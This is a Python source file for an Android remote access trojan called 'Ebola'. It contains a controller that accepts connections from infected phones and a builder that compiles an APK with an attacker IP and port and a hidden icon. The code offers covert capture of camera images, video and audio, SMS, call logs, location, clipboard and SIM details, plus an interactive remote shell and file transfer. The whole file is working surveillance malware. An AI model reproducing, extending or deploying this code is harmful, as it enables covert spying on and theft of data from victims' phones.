#!/usr/bin/python
# -*- coding: utf-8 -*-

import sys
import os
import base64
import time
import binascii
import select
import pathlib
import platform
import re
from subprocess import PIPE, run
import subprocess
import shutil
import socket
import threading
import itertools
import queue

sys.stdout.reconfigure(encoding='utf-8')

banner = """\033[1m\033[91m
    ______        ___     ___     _____    ___    ____    ________
   / ____/       / _ |   / _ |   / __ |  / _ |  / __ \  /  __  __/
  / __/         / / / | / / / | | |_/ | / / / | | |_/ / /  / /  / /
 / /___        / /_/ | / /_/ | |  __  / /_/ | | _, _/  / / /__
/_____/       \______/ \____/  |_| |_| \____/  |_| |_|  /_/  /____/

                                       \033[93m- By stevolkov
"""

pattern = '\"(\\d+\\.\\d+).*\"'

def stdOutput(type_=None):
    if type_=="error":col="31m";str="ERROR"
    if type_=="warning":col="33m";str="WARNING"
    if type_=="success":col="32m";str="SUCCESS"
    if type_ == "info":return "\033[1m[\033[33m\033[0m\033[1m\033[33mINFO\033[0m\033[1m] "
    message = "\033[1m[\033[31m\033[0m\033[1m\033["+col+str+"\033[0m\033[1m]\033[0m "
    return message


def animate(message):
    chars = "/â€”\\|"
    for char in chars:
        sys.stdout.write("\r"+stdOutput("info")+"\033[1m"+message+"\033[31m"+char+"\033[0m")
        time.sleep(.1)
        sys.stdout.flush()

def clearDirec():
    if(platform.system() == 'Windows'):
        clear = lambda: os.system('cls')
        direc = "\\"
    else:
        clear = lambda: os.system('clear')
        direc = "/"
    return clear,direc

clear,direc = clearDirec()
if not os.path.isdir(os.getcwd()+direc+"Dumps"):
    os.makedirs("Dumps")

def is_valid_ip(ip):
    m = re.match(r"^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$", ip)
    return bool(m) and all(map(lambda n: 0 <= int(n) <= 255, m.groups()))

def is_valid_port(port):
    i = 1 if port.isdigit() and len(port)>1  else  0
    return i

def execute(command):
    return run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=True)

def executeCMD(command,queue):
    result = run(command, stdout=PIPE, stderr=PIPE, universal_newlines=True, shell=True)
    queue.put(result)
    return result


def getpwd(name):
    return os.getcwd()+direc+name;

def help():
    helper="""
    Usage:
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a interactive shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
    """
    print(helper)

def getImage(client):
    print(stdOutput("info")+"\033[0mTaking Image")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    flag=0
    filename ="Dumps"+direc+"Image_"+timestr+'.jpg'
    imageBuffer=recvall(client) 
    imageBuffer = imageBuffer.strip().replace("END123","").strip()
    if imageBuffer=="":
        print(stdOutput("error")+"Unable to connect to the Camera\n")
        return
    with open(filename,'wb') as img:    
        try:
            imgdata = base64.b64decode(imageBuffer)
            img.write(imgdata)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except binascii.Error as e:
            flag=1
            print(stdOutput("error")+"Not able to decode the Image\n")
    if flag == 1:
        os.remove(filename)

def readSMS(client,data):
    print(stdOutput("info")+"\033[0mGetting "+data+" SMS")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    filename = "Dumps"+direc+data+"_"+timestr+'.txt'
    flag =0
    with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
        msg = recvall(client)
        try:
            txt.write(msg)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\n")
        except UnicodeDecodeError:
            flag = 1
            print(stdOutput("error")+"Unable to decode the SMS\n")
    if flag == 1:
        os.remove(filename)

def getFile(filename,ext,data):
    fileData = "Dumps"+direc+filename+"."+ext
    flag=0
    with open(fileData, 'wb') as file:
        try:
            rawFile = base64.b64decode(data)
            file.write(rawFile)
            print(stdOutput("success")+"Succesfully Downloaded in \033[1m\033[32m"+getpwd(fileData)+"\n")
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the Audio File")
    if flag == 1:
        os.remove(filename)

def putFile(filename):
    data = open(filename, "rb").read()
    encoded = base64.b64encode(data)
    return encoded

def shell(client):
    msg = "start"
    command = "ad"
    while True:
        msg = recvallShell(client)
        if "getFile" in msg:
            msg=" "
            msg1 = recvall(client)
            msg1 = msg1.replace("\nEND123\n","")
            filedata = msg1.split("|_|")
            getFile(filedata[0],filedata[1],filedata[2])
            
        if "putFile" in msg:
            msg=" "
            sendingData=""
            filename = command.split(" ")[1].strip()
            file = pathlib.Path(filename)
            if file.exists():
                encoded_data = putFile(filename).decode("UTF-8")
                filedata = filename.split(".")
                sendingData+="putFile"+"<"+filedata[0]+"<"+filedata[1]+"<"+encoded_data+"END123\n"
                client.send(sendingData.encode("UTF-8"))
                print(stdOutput("success")+f"Succesfully Uploaded the file \033[32m{filedata[0]+'.'+filedata[1]} in /sdcard/temp/")
            else:
                print(stdOutput("error")+"File not exist")

        if "Exiting" in msg:
            print("\033[1m\033[33m----------Exiting Shell----------\n")
            return
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        print(" ")
        command = input("\033[1m\033[36mebola@shell:~$\033[0m \033[1m")
        command = command+"\n"
        if command.strip() == "clear":
            client.send("test\n".encode("UTF-8"))
            clear()
        else:
            client.send(command.encode("UTF-8"))        

def getLocation(sock):
    msg = "start"
    while True:
        msg = recvall(sock)
        msg = msg.split("\n")
        for i in msg[:-2]:
            print(i)   
        if("END123" in msg):
            return
        print(" ")     

def recvall(sock):
    buff=""
    data = ""
    while "END123" not in data:
        data = sock.recv(4096).decode("UTF-8","ignore")
        buff+=data
    return buff


def recvallShell(sock):
    buff=""
    data = ""
    ready = select.select([sock], [], [], 3)
    while "END123" not in data:
        if ready[0]:
            data = sock.recv(4096).decode("UTF-8","ignore")
            buff+=data
        else:
            buff="bogus"
            return buff
    return buff

def stopAudio(client):
    print(stdOutput("info")+"\033[0mDownloading Audio")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag =0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Audio_"+timestr+".mp3"
    with open(filename, 'wb') as audio:
        try:
            audioData = base64.b64decode(data)
            audio.write(audioData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag=1
            print(stdOutput("error")+"Not able to decode the Audio File")
    print(" ")
    if flag == 1:
        os.remove(filename)


def stopVideo(client):
    print(stdOutput("info")+"\033[0mDownloading Video")
    timestr = time.strftime("%Y%m%d-%H%M%S")
    data= ""
    flag=0
    data=recvall(client) 
    data = data.strip().replace("END123","").strip()
    filename = "Dumps"+direc+"Video_"+timestr+'.mp4' 
    with open(filename, 'wb') as video:
        try:
            videoData = base64.b64decode(data)
            video.write(videoData)
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename))
        except binascii.Error:
            flag = 1
            print(stdOutput("error")+"Not able to decode the Video File\n")
    if flag == 1:
        os.remove("Video_"+timestr+'.mp4')

def callLogs(client):
    print(stdOutput("info")+"\033[0mGetting Call Logs")
    msg = "start"
    timestr = time.strftime("%Y%m%d-%H%M%S")
    msg = recvall(client)
    filename = "Dumps"+direc+"Call_Logs_"+timestr+'.txt'
    if "No call logs" in msg:
        msg.split("\n")
        print(msg.replace("END123","").strip())
        print(" ")
    else:
        with open(filename, 'w',errors="ignore", encoding="utf-8") as txt:
            txt.write(msg)
            txt.close()
            print(stdOutput("success")+"Succesfully Saved in \033[1m\033[32m"+getpwd(filename)+"\033[0m")
            if not os.path.getsize(filename):
                os.remove(filename)

def get_shell(ip,port):
    soc = socket.socket() 
    soc = socket.socket(type=socket.SOCK_STREAM)
    try:
        # Restart the TCP server on exit
        soc.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        soc.bind((ip, int(port)))
    except Exception as e:
        print(stdOutput("error")+"\033[1m %s"%e);exit()

    soc.listen(2)
    print(banner)
    while True:
        que = queue.Queue()
        t = threading.Thread(target=connection_checker,args=[soc,que])
        t.daemon = True
        t.start()
        while t.is_alive(): animate("Waiting for Connections  ")
        t.join()
        conn, addr = que.get()
        clear()
        print("\033[1m\033[33mGot connection from \033[31m"+"".join(str(addr))+"\033[0m")
        print(" ")
        while True:
            msg = conn.recv(4024).decode("UTF-8")
            if(msg.strip() == "IMAGE"):
                getImage(conn)
            elif("readSMS" in msg.strip()):
                content = msg.strip().split(" ")
                data = content[1]
                readSMS(conn,data)
            elif(msg.strip() == "SHELL"):
                shell(conn)
            elif(msg.strip() == "getLocation"):
                getLocation(conn)
            elif(msg.strip() == "stopVideo123"):
                stopVideo(conn)
            elif(msg.strip() == "stopAudio"):
                stopAudio(conn)
            elif(msg.strip() == "callLogs"):
                callLogs(conn)
            elif(msg.strip() == "help"):
                help()
            else:
                print(stdOutput("error")+msg) if "Unknown Command" in msg else print("\033[1m"+msg) if "Hello there" in msg else print(msg)
            message_to_send = input("\033[1m\033[36mInterpreter:/> \033[0m")+"\n"
            conn.send(message_to_send.encode("UTF-8"))
            if message_to_send.strip() == "exit":
                print(" ")
                print("\033[1m\033[32m\t (âˆ— ï½¥â€¿ï½¥)ï¾‰ã‚›\033[0m")
                sys.exit()
            if(message_to_send.strip() == "clear"):clear()


def connection_checker(socket,queue):
    conn, addr = socket.accept()
    queue.put([conn,addr])
    return conn,addr


def _project_root():
    return os.path.dirname(os.path.abspath(__file__))


def _escape_java_string(value):
    """Echappe une chaine pour l'inserer dans un litteral Java entre guillemets."""
    return str(value).replace("\\", "\\\\").replace('"', '\\"')


def _patch_config_java(config_path, ip, port, icon, token=None):
    """Met a jour IP/port/icon (et TOKEN si fourni) dans config.java."""
    with open(config_path, "r", encoding="utf-8") as f:
        src = f.read()
    new_src, n_ip = re.subn(r'(public\s+static\s+String\s+IP\s*=\s*)"[^"]*"',
                            lambda m: m.group(1) + '"' + _escape_java_string(ip) + '"', src, count=1)
    new_src, n_port = re.subn(r'(public\s+static\s+String\s+port\s*=\s*)"[^"]*"',
                              lambda m: m.group(1) + '"' + _escape_java_string(port) + '"', new_src, count=1)
    # config.icon=true signifie "masquer l'icone" cote MainActivity.
    # L'option CLI --icon signifie au contraire "icone visible" (defaut = masquee).
    new_src, n_icon = re.subn(r'(public\s+static\s+boolean\s+icon\s*=\s*)(true|false)',
                              lambda m: m.group(1) + ("false" if icon else "true"), new_src, count=1)
    n_tok = 0
    if token is not None:
        new_src, n_tok = re.subn(r'(public\s+static\s+String\s+TOKEN\s*=\s*)"[^"]*"',
                                 lambda m: m.group(1) + '"' + _escape_java_string(token) + '"', new_src, count=1)
    if n_ip != 1 or n_port != 1 or n_icon != 1 or (token is not None and n_tok != 1):
        raise RuntimeError(f"config.java: champs introuvables (IP={n_ip}, port={n_port}, icon={n_icon}, TOKEN={n_tok})")
    with open(config_path, "w", encoding="utf-8") as f:
        f.write(new_src)


def _find_android_sdk():
    """Cherche le SDK Android (ANDROID_HOME, emplacements standards)."""
    candidates = [
        os.environ.get("ANDROID_HOME"),
        os.environ.get("ANDROID_SDK_ROOT"),
        os.path.join(os.path.expanduser("~"), "AppData", "Local", "Android", "Sdk"),
        "C:\\android-sdk",
        os.path.join(os.path.expanduser("~"), "Android", "Sdk"),
    ]
    for c in candidates:
        if c and os.path.isdir(os.path.join(c, "platforms")):
            return c
    return None


def _build_with_gradle(ip, port, output, icon=None, token=None):
    """Compile Android_Code avec Gradle (aucun Compiled_apk requis)."""
    root = _project_root()
    android_dir = os.path.join(root, "Android_Code")
    config_path = os.path.join(android_dir, "app", "src", "main", "java",
                               "com", "example", "reverseshell2", "config.java")
    if not os.path.isfile(config_path):
        print(stdOutput("error") + "\033[1mAndroid_Code introuvable: " + config_path + "\033[0m")
        return False

    with open(config_path, "r", encoding="utf-8") as f:
        original_config = f.read()

    local_props_path = os.path.join(android_dir, "local.properties")
    created_local_props = False
    try:
        _patch_config_java(config_path, ip, port, icon, token)
        env = os.environ.copy()
        sdk = _find_android_sdk()
        if sdk:
            env["ANDROID_HOME"] = sdk
            env["ANDROID_SDK_ROOT"] = sdk
            if not os.path.isfile(local_props_path):
                with open(local_props_path, "w", encoding="utf-8") as f:
                    f.write("sdk.dir=" + sdk.replace("\\", "/") + "\n")
                created_local_props = True
        else:
            print(stdOutput("warning") + "\033[1mSDK Android non detecte (ANDROID_HOME/ANDROID_SDK_ROOT). "
                  "Gradle utilisera local.properties ou Android Studio.\033[0m")

        print(stdOutput("info") + "\033[0mConstruction de l'APK avec Gradle (Android_Code)...")
        if platform.system() == "Windows":
            gradlew = os.path.join(android_dir, "gradlew.bat")
            cmd = ["cmd.exe", "/c", gradlew, "assembleDebug", "--no-daemon"]
        else:
            gradlew = os.path.join(android_dir, "gradlew")
            cmd = ["/bin/sh", gradlew, "assembleDebug", "--no-daemon"]
            try:
                os.chmod(gradlew, 0o755)
            except Exception:
                pass
        if not os.path.isfile(gradlew):
            print(stdOutput("error") + "\033[1mgradlew introuvable dans Android_Code\033[0m")
            return False

        try:
            proc = subprocess.run(cmd, cwd=android_dir, env=env)
        except Exception as e:
            print(stdOutput("error") + f"\033[1mEchec lancement Gradle: {e}\033[0m")
            return False
        if proc.returncode != 0:
            print(stdOutput("error") + f"\033[1mBuild Gradle echoue (code {proc.returncode}). "
                  "Verifiez que le SDK Android et JDK 17 sont installes.\033[0m")
            return False

        built_apk = os.path.join(android_dir, "app", "build", "outputs", "apk", "debug", "app-debug.apk")
        if not os.path.isfile(built_apk):
            print(stdOutput("error") + f"\033[1mAPK genere introuvable: {built_apk}\033[0m")
            return False
        out_path = output if output else "karma.apk"
        out_path = os.path.abspath(out_path)
        out_dir = os.path.dirname(out_path)
        if out_dir and not os.path.isdir(out_dir):
            os.makedirs(out_dir, exist_ok=True)
        shutil.copyfile(built_apk, out_path)
        print(stdOutput("success") + "\033[1mAPK compile et signe (debug) dans \033[1m\033[32m"
              + out_path + "\033[0m")
        return True
    finally:
        # Restaure config.java pour ne pas laisser le depot modifie
        try:
            with open(config_path, "w", encoding="utf-8") as f:
                f.write(original_config)
        except Exception:
            pass
        if created_local_props:
            try:
                os.remove(local_props_path)
            except Exception:
                pass


def _build_with_compiled_apk(ip, port, output, ngrok=False, ng=None, icon=None):
    """Ancienne methode : patch config.smali puis rebuild via apktool (necessite Compiled_apk)."""
    editor = os.path.join(_project_root(), "Compiled_apk", "smali", "com", "example",
                          "reverseshell2", "config.smali")
    try:
        with open(editor, "r") as f:
            file = f.readlines()
        #Very much uncertaninity but cant think any other way to do it xD
        file[18] = file[18][:21] + "\"" + ip + "\"" + "\n"
        file[23] = file[23][:21] + "\"" + port + "\"" + "\n"
        file[28] = file[28][:15] + " 0x0" + "\n" if icon else file[28][:15] + " 0x1" + "\n"
        str_file = "".join([str(elem) for elem in file])
        with open(editor, "w") as f:
            f.write(str_file)
    except Exception as e:
        print(e)
        return False
    java_version = execute("java -version")
    if java_version.returncode:
        print(stdOutput("error") + "Java not installed or found")
        return False
    print(stdOutput("info") + "\033[0mGenerating APK")
    outFileName = output if output else "karma.apk"
    que = queue.Queue()
    t = threading.Thread(target=executeCMD, args=["java -jar Jar_utils/apktool.jar b Compiled_apk  -o " + outFileName, que],)
    t.start()
    while t.is_alive(): animate("Building APK ")
    t.join()
    print(" ")
    resOut = que.get()
    if not resOut.returncode:
        print(stdOutput("success") + "Successfully apk built in \033[1m\033[32m" + getpwd(outFileName) + "\033[0m")
        print(stdOutput("info") + "\033[0mSigning the apk")
        t = threading.Thread(target=executeCMD, args=["java -jar Jar_utils/sign.jar -a " + outFileName + " --overwrite", que],)
        t.start()
        while t.is_alive(): animate("Signing Apk ")
        t.join()
        print(" ")
        resOut = que.get()
        if not resOut.returncode:
            print(stdOutput("success") + "Successfully signed the apk \033[1m\033[32m" + outFileName + "\033[0m")
            return True
        else:
            print("\r" + resOut.stderr)
            print(stdOutput("error") + "Signing Failed")
            return False
    else:
        print("\r" + resOut.stderr)
        print(stdOutput("error") + "Building Failed")
        return False


def build(ip, port, output, ngrok=False, ng=None, icon=None, token=None):
    """Construit l'APK configure avec IP/port.

    - Si Compiled_apk/smali/.../config.smali existe : ancienne methode apktool.
    - Sinon : compilation directe du projet Android_Code avec Gradle
      (IP/port/icon/token injectes dans config.java, restaure ensuite).
    """
    smali_config = os.path.join(_project_root(), "Compiled_apk", "smali", "com", "example",
                                "reverseshell2", "config.smali")
    if os.path.isfile(smali_config):
        ok = _build_with_compiled_apk(ip, port, output, ngrok=ngrok, ng=ng, icon=icon)
    else:
        print(stdOutput("info") + "\033[0m\033[1mCompiled_apk absent : compilation via Android_Code/Gradle\033[0m")
        ok = _build_with_gradle(ip, port, output, icon=icon, token=token)
    if not ok:
        return False
    if ngrok:
        # Les tunnels ngrok sont geres par ebolarat.py (serveur multi-client),
        # plus par l'ancien get_shell mono-client.
        pass
    print(" ")
    return True

